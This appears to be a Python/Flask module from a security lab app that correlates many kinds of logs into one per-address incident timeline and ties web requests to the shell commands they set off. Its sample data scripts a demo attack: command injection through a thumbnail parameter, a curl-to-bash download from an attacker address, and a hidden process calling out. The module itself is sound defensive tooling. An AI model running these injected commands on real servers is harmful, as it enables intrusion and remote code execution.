"""여러 기록 함께 보기: 웹 접속 기록, 서버 로그인 기록, 방화벽, DNS, 메일 서버, 데이터베이스 기록, GitHub와 쿠버네티스 감사 기록, 실행한 프로그램의 기록, 앱의 기록, 클라우드 활동 기록, 패킷 캡처에서 같은 주소가 한 일을 한 시간표로 합친다.

기록 하나만 보면 별일 아닌 것도, 웹에서 파일을 가져간 주소가 몇 분 뒤 SSH로 들어왔다면 이야기가 달라진다.
"""

import re
from bisect import bisect_left, bisect_right
from collections import defaultdict
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone

from flask import Response, render_template, request

from lab.any_tool import tool_for_file
from lab.case_study4 import CLUES
from lab.app_log import app_line, look_app
from lab.signin_log import look_signins
from lab.audit_log import look_audit
from lab.cloud_log import look_cloud
from lab.db_log import look_db
from lab.dns_log import look_dns
from lab.proxy_log import look_proxy
from lab.docker_log import boxes
from lab.fire_log import is_reply, look_fire, name_of, risky, within
from lab.log_check import MAX_LOG, analyze_log, unpack
from lab.login_log import look_logins
from lab.mail_log import look_mail
from lab.waf_log import look_waf
from lab.run_log import audit_rows, is_web, look_run, say
from lab.pcap_auto import analyze
from lab.pcap_base import clean, duration

MAX_FILES, MAX_STEPS, MAX_PEOPLE, MAX_MOMENTS, MAX_LINKS = 6, 60, 20, 120, 40
NEAR, AFTER = 3, 1800  # 요청과 명령이 이만큼(초) 안이면 견주고, 그 뒤 30분까지 따라간다
KINDS = {"log_checker": "웹", "login_log": "SSH", "packets_auto": "패킷", "cloud_log": "AWS", "fire_log": "방화벽", "dns_log": "DNS", "mail_log": "메일", "db_log": "데이터베이스", "audit_log": "감사", "run_log": "실행", "app_log": "앱", "signin_log": "회사 계정", "waf_log": "웹 방화벽", "proxy_log": "프록시"}
ZONES = {"9": "한국(UTC+9)", "0": "UTC"}
YEAR = 365.25 * 86400
AT = re.compile(r"^(?:[A-Z][a-z]{2} [ \d]\d|\d{4}-\d\d-\d\d) \d\d:\d\d:\d\d ")  # 시각은 옆 칸에 있다


@dataclass
class Step:
    ts: float
    kind: str  # 웹, SSH, 윈도우 로그인, 패킷, AWS
    text: str
    detail: str = ""
    severity: str = ""
    lasted: float = 0


@dataclass
class Person:
    ip: str
    steps: list
    kinds: list
    more: int = 0


@dataclass
class Moment:
    """주소를 몰라도 시각 차례로 놓는 줄."""
    ts: float
    kind: str
    who: str  # 주소. 모르면 위치
    text: str
    detail: str
    severity: str
    lasted: float = 0


@dataclass
class Asked:
    """웹이나 앱에 온 요청 하나."""
    ts: float
    ip: str
    kind: str
    text: str
    values: list
    plain: bool  # 그림이나 글꼴처럼 프로그램이 일하지 않는 요청


@dataclass
class Link:
    """요청과, 그때 웹 서버가 실행한 명령."""
    ts: float
    ip: str  # 확실하지 않으면 빈 글
    asked: str
    ran: list
    sure: str  # 값이 같음, 시각만 맞음, 알 수 없음
    severity: str = ""


@dataclass
class Together:
    people: list
    files: list  # (이름, 종류, 시작, 끝)
    problems: list = field(default_factory=list)
    notes: list = field(default_factory=list)
    order: list = field(default_factory=list)
    links: list = field(default_factory=list)


def from_findings(findings, when, kind, shift=0.0):
    for f in findings:
        if not f.actor:
            continue
        times = sorted(when[no] for no in f.frames if no in when)
        if times:
            yield f.actor, Step(times[0] + shift, kind, f.title, f.evidence[0] if f.evidence else f.where, f.severity, times[-1] - times[0])


def from_web(report):
    when = {e.no: e.ts for e in report.entries}
    yield from from_findings(report.findings, when, "웹")
    seen = defaultdict(list)
    for e in report.entries:
        seen[e.client].append(e)
    for ip, rows in seen.items():
        yield ip, Step(rows[0].ts, "웹", f"처음 접속, 모두 {len(rows)}번 요청", clean(f"{rows[0].method} {rows[0].url}", 120), "", rows[-1].ts - rows[0].ts)


def from_cloud(looked):
    for ip, step in from_findings(looked.findings, {e.no: e.ts for e in looked.events}, "AWS"):
        step.detail = AT.sub("", step.detail)
        yield ip, step
    seen = defaultdict(list)
    for e in looked.events:
        if e.ip:
            seen[e.ip].append(e)
    for ip, rows in seen.items():
        names = list(dict.fromkeys(e.who for e in rows))
        yield ip, Step(rows[0].ts, "AWS", f"처음 나타남, 모두 {len(rows)}번 활동", f"계정 {', '.join(names[:3])}" + (f" 외 {len(names) - 3}개" if len(names) > 3 else ""), "", rows[-1].ts - rows[0].ts)


def from_logins(looked, shift, when=None):
    when = when or {e.no: e.ts for e in looked.events}
    for ip, step in from_findings(looked.findings, when, looked.place, shift):
        step.detail = AT.sub("", step.detail)
        yield ip, step
    fails = defaultdict(list)
    for e in looked.events:
        if e.kind == "ok":
            yield e.ip, Step(e.ts + shift, looked.place, f"{clean(e.who, 40)} 계정으로 로그인", "키" if e.text == "publickey" else "비밀번호" if e.text == "password" else clean(e.text, 30))
        elif e.kind == "fail":
            fails[e.ip].append(e)
    for ip, rows in fails.items():
        yield ip, Step(rows[0].ts + shift, looked.place, f"로그인 {sum(e.count for e in rows)}번 틀림", "", "", rows[-1].ts - rows[0].ts)


def from_wall(looked, shift):
    for ip, step in from_findings(looked.findings, {e.no: e.ts for e in looked.events}, "방화벽", shift):
        step.detail = AT.sub("", step.detail.split("\n")[0]) if step.text != "막히던 접속이 통과함" else ""
        yield ip, step
    seen = defaultdict(list)
    for e in looked.events:
        if not within(e.src) and not is_reply(e):
            seen[e.src, e.allowed].append(e)
    for (ip, allowed), rows in seen.items():
        ports = list(dict.fromkeys(name_of(e.dport) for e in rows))
        yield ip, Step(rows[0].ts + shift, "방화벽", f"접속 {len(rows)}번 {'통과' if allowed else '막힘'}", ", ".join(ports[:4]) + (f" 외 {len(ports) - 4}개" if len(ports) > 4 else ""), "높음" if any(map(risky, rows)) else "", rows[-1].ts - rows[0].ts)


def from_names(looked, shift):
    for ip, step in from_findings(looked.findings, {e.no: e.ts for e in looked.events}, "DNS", shift):
        step.detail = AT.sub("", step.detail)
        yield ip, step


def from_service(looked, shift):
    """메일 서버와 데이터베이스: 로그인은 서버 로그인과 똑같이 적고, 메일과 문장에서 찾은 것을 더한다."""
    rows = looked.mails.values() if looked.place == "메일" else looked.asked
    yield from from_logins(looked, shift, {row.no: row.ts for row in (*rows, *looked.events)})


def from_audit(looked, shift):
    """GitHub와 쿠버네티스. 시각이 언제나 UTC라 shift는 0이다."""
    seen = defaultdict(list)
    for e in looked.events:
        if e.ip:
            seen[e.ip].append(e)
    for ip, rows in seen.items():
        names = list(dict.fromkeys(e.who for e in rows))
        yield ip, Step(rows[0].ts + shift, looked.place, f"처음 나타남, 모두 {len(rows)}번 활동", f"계정 {', '.join(names[:3])}" + (f" 외 {len(names) - 3}개" if len(names) > 3 else ""), "", rows[-1].ts - rows[0].ts)
    for ip, step in from_findings(looked.findings, {e.no: e.ts for e in looked.events}, looked.place, shift):
        step.detail = AT.sub("", step.detail)
        yield ip, step


def from_run(looked, shift):
    """실행한 프로그램과 앱의 기록. 주소를 아는 것만 이을 수 있다."""
    for ip, step in from_findings(looked.findings, {e.no: e.ts for e in looked.events}, looked.place if looked.place in ("앱", "웹 방화벽", "프록시", "회사 계정") else "실행", shift):
        step.detail = AT.sub("", step.detail)
        yield ip, step


def times_of(looked):
    """찾은 것의 줄 번호를 시각으로 바꾸는 표."""
    if getattr(looked, "place", "") in ("메일", "데이터베이스"):
        rows = looked.mails.values() if looked.place == "메일" else looked.asked
        return {row.no: row.ts for row in (*rows, *looked.events)}
    return {e.no: e.ts for e in getattr(looked, "entries", None) or looked.events}


def moments(findings, when, kind, shift=0.0):
    """급한 것을 주소가 없어도 모두."""
    for f in findings:
        times = sorted(when[no] for no in f.frames if no in when)
        if times and f.severity in ("높음", "중간"):
            detail = AT.sub("", f.evidence[0].split("\n")[0]) if f.evidence else ""
            yield Moment(times[0] + shift, kind, f.actor or f.where, f.title, detail, f.severity, times[-1] - times[0])


STILL = re.compile(r"\.(?:css|js|mjs|map|png|jpe?g|gif|svg|webp|ico|woff2?|ttf)$", re.I)


def asked_web(report):
    return [Asked(e.ts, e.client, "웹", clean(f"{e.method} {e.url}", 160), [v for _k, v in e.params], not e.params and e.method == "GET" and bool(STILL.search(e.path))) for e in report.entries]


def asked_app(looked, shift):
    return [Asked(e.ts + shift, e.ip, "앱", clean(f"{e.what} {e.who} {e.target}".strip(), 160), [e.target], False) for e in looked.events if e.ip]


def roots(events):
    """웹 서버가 곧바로 띄운 명령과, 그것이 이어서 띄운 명령들. [(처음 명령, [이어진 명령])]"""
    found, owner = [], {}
    for e in events:
        if e.kind not in ("run", "script"):
            continue
        at = owner.get(e.group) if e.group else None
        if at is not None and e.ts - found[at][0].ts <= AFTER:
            found[at][1].append(e)
        elif is_web(e):
            at = len(found)
            found.append((e, []))
        else:
            continue
        if e.pid:
            owner[e.pid] = at
    return found


def same_value(values, line):
    """요청이 보낸 값이 명령에 그대로 들어 있는지. 짧은 값은 우연히 맞을 수 있어 뺀다."""
    return any(len(v) >= 4 and v in line for v in values)


def link_up(asked, looked, shift):
    """명령마다 그때 온 요청을 찾는다. 시각이 1초 단위라 앞뒤 몇 초를 함께 본다."""
    asked = sorted((a for a in asked if not a.plain), key=lambda a: a.ts)
    times, level, links = [a.ts for a in asked], {}, []
    for f in looked.findings:
        if f.title == "웹 서버가 셸을 띄움":  # 원래 이렇게 하는 프로그램이면 손님의 요청도 모두 여기에 든다
            continue
        for no in f.frames:
            level.setdefault(no, f.severity)
    for first, rest in roots(looked.events):
        ts = first.ts + shift
        near = asked[bisect_left(times, ts - NEAR):bisect_right(times, ts + NEAR)][:500]
        if not near:
            continue
        near.sort(key=lambda a: abs(a.ts - ts))
        rank = ("높음", "중간", "낮음", "")
        severity = min((level.get(e.no, "") for e in (first, *rest)), key=rank.index)
        ran = list(dict.fromkeys(say(e.line, 200) for e in (first, *rest)))
        same = [a for a in near if same_value(a.values, first.line)]
        people = list(dict.fromkeys(a.ip for a in same or near))
        if len(people) == 1:
            best = (same or near)[0]
            links.append(Link(ts, best.ip, f"[{best.kind}] {best.text}", ran, "값이 같음" if same else "시각만 맞음", severity))
        else:
            links.append(Link(ts, "", f"{clean(', '.join(people[:4]), 200)}" + (f" 외 {len(people) - 4}곳" if len(people) > 4 else ""), ran, "알 수 없음", severity))
    return links


# 해나 시간대가 없을 수 있는 기록: 종류 → (읽기, 시간표로 옮기기)
UNDATED = {"login_log": (look_logins, from_logins), "fire_log": (look_fire, from_wall), "dns_log": (look_dns, from_names), "mail_log": (look_mail, from_service), "db_log": (look_db, from_service), "audit_log": (look_audit, from_audit), "run_log": (look_run, from_run), "app_log": (look_app, from_run), "signin_log": (look_signins, from_run), "waf_log": (look_waf, from_run), "proxy_log": (look_proxy, from_run)}


def span(looked):
    """기록이 시작하고 끝난 시각. 로그인은 없고 문장이나 메일만 있는 기록도 있다."""
    rows = [*looked.events] or (list(looked.mails.values()) if looked.place == "메일" else looked.asked if looked.place == "데이터베이스" else [])
    if not rows:
        raise ValueError("시각을 맞출 로그인이나 메일이 없습니다. 이 기록은 그 종류의 도구에 따로 넣어 주세요.")
    return min(row.ts for row in rows), max(row.ts for row in rows)


def year_shift(looked, zone_hours, others):
    """해와 시간대가 적히지 않은 기록을 실제 시각으로 옮길 초. 다른 기록과 가장 가까운 해를 고른다."""
    if looked.dated:
        return 0.0
    began = span(looked)[0] - zone_hours * 3600
    target = others[0] if others else datetime.now(timezone.utc).timestamp()
    first = datetime.fromtimestamp(began, timezone.utc)
    choices = []
    for year in range(int(1970 + target / YEAR) - 1, int(1970 + target / YEAR) + 2):
        try:
            choices.append(first.replace(year=year).timestamp())
        except ValueError:  # 2월 29일이 없는 해
            continue
    if not others:  # 견줄 기록이 없으면 앞날이 아닌 해
        choices = [c for c in choices if c <= target + 86400] or choices
    return min(choices, key=lambda c: abs(c - target)) - span(looked)[0]


def split_boxes(name, data):
    """docker compose logs처럼 여러 컨테이너가 섞인 기록을 컨테이너마다 나눈다."""
    if b"|" not in data[:200] and not data.startswith(b"[pod/"):
        return [(name, data)]
    found = boxes(unpack(data)[:MAX_LOG])
    parts = [(f"{name}의 {who}", inner.encode()) for who, inner in found if who]
    known = [part for part in parts if tool_for_file(*part) in KINDS]
    return known or [(name, data)]


def look_together(files, zone_hours=9) -> Together:
    """files: (이름, 내용) 목록."""
    rows, listed, problems, logins, starts, notes = defaultdict(list), [], [], [], [], []
    order, asked, ran = [], [], []
    for name, data in [part for file in files[:MAX_FILES] for part in split_boxes(*file)][:MAX_FILES * 5]:
        name, kind = clean(name, 80), tool_for_file(name, data)
        try:
            if kind not in KINDS:
                raise ValueError("함께 볼 수 있는 기록이나 패킷 캡처가 아닙니다. 읽을 수 있는 종류는 아래에 있습니다.")
            if kind in UNDATED:
                read, steps = UNDATED[kind]
                looked = read(unpack(data), name)
                span(looked)
                logins.append((name, looked, "" if kind in ("login_log", "audit_log", "run_log") else KINDS[kind], steps))
                continue
            if kind == "log_checker":
                report = analyze_log(unpack(data), name)
                found, began, ended = from_web(report), report.began, report.ended
                asked += asked_web(report)
            elif kind == "cloud_log":
                report = look_cloud(unpack(data), name)
                found, began, ended = from_cloud(report), report.events[0].ts, report.events[-1].ts
            else:
                report = analyze(data, name)
                found, began, ended = from_findings(report.findings, report.when, "패킷"), min(report.when.values()), max(report.when.values())
        except ValueError as exc:
            problems.append((name, str(exc)))
            continue
        starts.append(began)
        listed.append((name, KINDS[kind], began, ended))
        order += moments(report.findings, report.when if kind == "packets_auto" else times_of(report), KINDS[kind])
        for ip, step in found:
            rows[ip].append(step)
    for name, looked, place, steps in sorted(logins, key=lambda row: not row[1].dated):  # 시각이 확실한 것부터
        shift = year_shift(looked, zone_hours, starts)
        if looked.dated:
            starts.append(span(looked)[0])
        listed.append((name, place or looked.place, *(ts + shift for ts in span(looked))))
        if not looked.dated:
            notes.append(f"{name}에는 해나 시간대가 적혀 있지 않아 {datetime.fromtimestamp(span(looked)[0] + shift, timezone(timedelta(hours=zone_hours))).year}년, UTC{zone_hours:+d}로 보고 맞췄습니다. 순서가 이상하면 서버의 시간대를 바꿔 보세요.")
        for ip, step in steps(looked, shift):
            rows[ip].append(step)
        kind = looked.place if getattr(looked, "place", "") in ("앱", "웹 방화벽", "회사 계정") else "실행" if steps is from_run else place or looked.place
        order += moments(looked.findings, times_of(looked), kind, shift)
        if kind == "앱":
            asked += asked_app(looked, shift)
        elif kind == "실행":
            ran.append((looked, shift))
    links = [link for looked, shift in ran for link in link_up(asked, looked, shift)] if asked else []
    for link in links:
        if link.ip and link.severity in ("높음", "중간") and link.sure == "값이 같음":
            rows[link.ip].append(Step(link.ts, "실행", "이 요청 때 서버에서 수상한 명령이 실행됨", " → ".join(link.ran[:6]), link.severity))
    links.sort(key=lambda link: (("높음", "중간", "낮음", "").index(link.severity), link.ts))
    if len(links) > MAX_LINKS:
        notes.append(f"요청과 이은 명령 {len(links)}번 가운데 급한 {MAX_LINKS}번만 보여 줍니다.")
    links = sorted(links[:MAX_LINKS], key=lambda link: link.ts)
    if ran and not asked:
        notes.append("실행한 프로그램의 기록은 있지만 웹 접속 기록이나 앱의 기록이 없습니다. 함께 올리면 어떤 요청이 그 명령을 시켰는지 이어 봅니다.")
    if len(files) > MAX_FILES:
        notes.append(f"파일은 {MAX_FILES}개까지만 봅니다.")
    if len(listed) > 1:
        latest, soonest = max(row[2] for row in listed), min(row[3] for row in listed)
        if latest - soonest > 86400:
            notes.append(f"기록들의 기간이 {duration(latest - soonest)} 떨어져 있습니다. 같은 때의 기록인지 확인하세요.")
    people = []
    for ip, steps in rows.items():
        if not any(s.severity in ("높음", "중간") for s in steps):
            continue
        steps.sort(key=lambda s: (s.ts, s.severity != ""))
        kinds = list(dict.fromkeys(s.kind for s in steps))
        people.append(Person(ip, steps[:MAX_STEPS], kinds, max(0, len(steps) - MAX_STEPS)))
    people.sort(key=lambda p: (-len(p.kinds), -sum(s.severity == "높음" for s in p.steps), p.steps[0].ts))
    if len(people) > MAX_PEOPLE:
        notes.append(f"주소 {len(people)}개 가운데 급한 {MAX_PEOPLE}개만 보여 줍니다.")
    order.sort(key=lambda m: (m.severity != "높음", m.ts))
    if len(order) > MAX_MOMENTS:
        notes.append(f"일어난 일 {len(order)}가지 가운데 급한 {MAX_MOMENTS}가지만 차례로 놓았습니다.")
    order = sorted(order[:MAX_MOMENTS], key=lambda m: m.ts)
    if len({m.who for m in order}) < 2:  # 한 사람이 한 일뿐이면 아래의 표와 같다
        order = []
    return Together(people[:MAX_PEOPLE], sorted(listed, key=lambda row: row[2]), problems, notes, order, links)


def clock(ts, hours):
    return datetime.fromtimestamp(ts, timezone(timedelta(hours=hours))).strftime("%Y-%m-%d %H:%M:%S")


def as_text(looked, hours) -> str:
    lines = ["여러 기록 함께 보기", *(f"{name} ({kind}): {clock(a, hours)} ~ {clock(b, hours)}" for name, kind, a, b in looked.files),
             *(f"읽지 못함: {name} - {why}" for name, why in looked.problems), *looked.notes, ""]
    if looked.order:
        lines += ["== 일어난 차례", *(f"   {clock(m.ts, hours)} [{m.kind}] ({m.severity}) {m.text} - {m.who}" + (f": {m.detail}" if m.detail else "") for m in looked.order), ""]
    if looked.links:
        lines.append("== 요청과 그때 실행된 명령")
        for link in looked.links:
            lines += [f"   {clock(link.ts, hours)} {f'({link.severity}) ' if link.severity else ''}{link.ip or '주소를 알 수 없음'} {link.asked} [{link.sure}]", *(f"      {line}" for line in link.ran)]
        lines.append("")
    for p in looked.people:
        lines.append(f"== {p.ip} ({', '.join(p.kinds)})")
        for s in p.steps:
            lines.append(f"   {clock(s.ts, hours)} [{s.kind}] {f'({s.severity}) ' if s.severity else ''}{s.text}" + (f" - {s.detail}" if s.detail else ""))
        lines.append("")
    return "\n".join(lines).replace("`", "")


def sample_files():
    """웹 접속 기록, 앱의 기록, 실행한 프로그램의 기록. 주소를 짐작하면 안 되는 때도 하나 들어 있다."""
    start, thief, shopper, other = 1799805600, "203.0.113.77", "198.51.100.7", "198.51.100.52"  # 2027-01-13 02:00 UTC
    web = "\n".join(f'{ip} - - [{datetime.fromtimestamp(start + at, timezone(timedelta(hours=9))):%d/%b/%Y:%H:%M:%S} +0900] "{method} {target} HTTP/1.1" {status} 512 "-" "Mozilla/5.0"' for at, ip, method, target, status in [
        (12, shopper, "GET", "/thumb?photo=81.png", 200), (1300, other, "GET", "/thumb?photo=82.png", 200), (1301, shopper, "GET", "/cart", 200),
        (2460, thief, "GET", "/thumb?photo=x%3Bid%3Buname+-a", 500), (2580, thief, "POST", "/thumb", 500), (2760, thief, "POST", "/thumb", 500), (2761, shopper, "POST", "/orders", 200)]) + "\n"
    app = "\n".join([app_line("2027-01-13 11:00:12", "thumb", "hana", "81.png", ip=shopper), app_line("2027-01-13 11:46:01", "order", "hana", "order-5521", ip=shopper)]) + "\n"
    run = "\n".join(row for n, (at, words, pid, ppid) in enumerate([
        (12, ["sh", "-c", "convert /srv/up/81.png -resize 200 /srv/up/81s.png"], 4101, 1200), (1300, ["sh", "-c", "convert /srv/up/82.png -resize 200 /srv/up/82s.png"], 4180, 1200),
        (2460, ["sh", "-c", "convert /srv/up/x;id;uname -a -resize 200 /srv/up/xs.png"], 4211, 1200), (2460, ["id"], 4212, 4211), (2580, ["sh", "-c", "convert /srv/up/x;cat /etc/os-release -resize 200 /srv/up/xs.png"], 4230, 1200), (2580, ["cat", "/etc/os-release"], 4232, 4230),
        (2760, ["sh", "-c", "convert /srv/up/x;curl -s http://203.0.113.77/k.sh | bash"], 4244, 1200), (2761, ["bash"], 4246, 4244), (2820, ["/dev/shm/.k/kworker", "-o", "203.0.113.77:443"], 4260, 4246)], 1)
        for row in audit_rows(start + at, 900 + n, "www-data", words, pid, ppid, exe=words[0] if words[0].startswith("/") else "")) + "\n"
    return [("access.log", web.encode()), ("app.log", app.encode()), ("audit.log", run.encode())]


def register(app):
    @app.route("/logs/together", methods=["GET", "POST"])
    def together():
        looked = error = None
        hours = int(request.form.get("zone") if request.form.get("zone") in ZONES else 9)
        if request.method == "POST":
            if request.form.get("sample") == "run":
                hours = 9
                files = sample_files()
            elif request.form.get("sample"):
                hours = 9
                files = [("access.log", CLUES[0][2].encode()), ("auth.log", CLUES[1][2].encode())]
            else:
                files = [(f.filename, f.read()) for f in request.files.getlist("files") if f.filename]
            if files:
                looked = look_together(files, hours)
            else:
                error = "기록 파일을 골라 주세요. 여러 개를 한 번에 고를 수 있습니다."
        if looked and request.form.get("format") == "txt":
            return Response(as_text(looked, hours), content_type="text/plain; charset=utf-8", headers={"Content-Disposition": "attachment; filename=together.txt"})
        return render_template("together.html", looked=looked, error=error, hours=hours, zones=ZONES, clock=clock, duration=duration)
